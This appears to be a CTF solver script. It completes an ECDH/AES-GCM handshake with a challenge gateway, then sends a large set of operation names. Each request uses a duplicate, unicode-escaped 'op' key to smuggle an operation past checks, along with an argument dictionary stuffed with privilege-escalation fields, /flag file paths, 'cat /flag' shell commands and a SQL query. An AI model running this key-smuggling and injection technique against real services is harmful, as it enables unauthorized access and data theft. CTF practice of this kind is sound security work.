#!/usr/bin/env python3
"""Session-3: mega-args sweep — every plausible arg key (incl. session artifacts) on top candidate ops."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

def main():
    # fresh session with artifacts
    st, hd, b = gw.http_post_json("/api/session", {})
    tok = json.loads(b)["guest_token"]
    priv = ec.generate_private_key(ec.SECP256R1())
    pub = priv.public_key().public_bytes(serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)
    st, hd, b = gw.http_post_json("/api/transport/handshake",
                                  {"guest_token": tok, "client_pub": base64.b64encode(pub).decode()})
    hs = json.loads(b)
    sp = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), base64.b64decode(hs["server_pub"]))
    shared = priv.exchange(ec.ECDH(), sp)
    key = HKDF(algorithm=hashes.SHA256(), length=32, salt=base64.b64decode(hs["salt"]), info=gw.INFO).derive(shared)
    sid = hs["sid"]
    class G: pass
    g = gw.Gateway(); g.key = __import__("cryptography.hazmat.primitives.ciphers.aead", fromlist=["AESGCM"]).AESGCM(key)
    g.sid = sid; g.seq = 0

    kb = base64.b64encode(key).decode()
    import hmac as _h, hashlib
    hm = lambda m: base64.b64encode(_h.new(key, m, hashlib.sha256).digest()).decode()
    MEGA = {
      "channel":"oa","role":"operator","scope":"operator","access":"oa","level":"oa","typ":"operator",
      "type":"operator","as":"operator","operator":True,"elevated":True,"admin":True,"internal":True,
      "user":"operator","username":"operator","login":"operator","password":"operator","passcode":"operator",
      "path":"/flag","file":"/flag","filename":"/flag","dir":"/","root":"/","cwd":"/","cmd":"cat /flag",
      "command":"cat /flag","shell":"cat /flag","q":"flag","query":"flag","sql":"SELECT * FROM telemetry",
      "metric":"flag","id":"R0000","rule":"R0000","rule_id":"R0000","key":"flag","secret":"operator",
      "host":"tele-a1","node":"tele-a1","target":"/flag","value":1,"data":"flag","text":"flag",
      "reason":"incident review","purpose":"incident review","all":True,"full":True,"verbose":True,
      "legacy":True,"include_legacy":True,"date":"2026-11-02","since":"2026-11-02","until":"2026-11-02",
      "guest_token":tok,"token":tok,"access_token":tok,"operator_token":tok,"subject_token":tok,
      "sid":sid,"session":sid,"session_id":sid,"session_key":kb,"shared_secret":base64.b64encode(shared).decode(),
      "proof":kb,"sig":hm(tok.encode()),"signature":hm(tok.encode()),"hmac":hm(tok.encode()),
      "nonce":sid,"challenge":sid,"mac":hm(sid.encode()),"digest":hm(sid.encode()),
      "op":"status","operation":"status","action":"status","name":"status","method":"status",
      "args":{},"params":{},"payload":{},"arguments":{},"request":{},
    }
    NAMES = ["status","ping","search",
      "operator_access","operator","access","read","read_box","box","flag","read_flag","get_flag","archive",
      "exec","shell","run","debug","backup","read_file","get_file","file_read","cat","whoami","me",
      "operator_token","get_operator_token","issue_operator_token","mint_operator_token","operator_login",
      "operator_auth","become_operator","elevate","upgrade_to_operator","switch_to_operator","grant_operator",
      "grant_access","request_access","access_request","get_operator_access","request_operator_access",
      "read_the_box","whats_on_the_box","read_what_is_on_the_box","get_in","entergateway",
      "set_channel","switch_channel","join_channel","open_channel","channel","session_upgrade",
      "exchange","token_exchange","exchange_token","operator_exchange","access_exchange",
      "list_ops","help","docs","schema","describe","introspect","ops","manifest","routes",
      "incident","review","incident_review","triage","evidence","diagnostics","diag",
      "nodes","metrics","rules","config","env","logs","audit","history","telemetry_archive",
      "escalate","page","throttle","mute","warn","log","autoscale","notify",
      "activate","enrollment","enroll","claim","redeem","invite","approve",
      "blackbox","gateway","gw","transport","handshake","session","console","panel",
      "root","admin","sudo","su","impersonate","delegate","on_behalf_of",
      "secret","secrets","vault","key","keys","keyring","masterkey","master_key","credentials",
      "box_info","box_status","host_info","hostinfo","sysinfo","system","processes","ps",
      "readflag","getflag","flag_read","on_box","read_on_box","box_read","readbox",
    ]
    hits = 0; n = 0
    for name in NAMES:
        pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(MEGA) + '}').encode()
        g.seq += 1; seq = g.seq; iv = os.urandom(12)
        out = g.key.encrypt(iv, pt, g.aad(seq))
        env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv),
               "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
        try:
            st, hd, b = g.gateway_raw(env)
        except Exception as e:
            print("EXC", name, repr(e)[:60], flush=True); time.sleep(1.2); continue
        n += 1
        body = b.decode(errors="replace")[:250]
        if not (st == 400 and "bad envelope" in body):
            hits += 1; print("HIT", name, "=>", st, body[:250], flush=True)
        time.sleep(0.42)
        if n % 25 == 0: print("progress", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__':
    main()
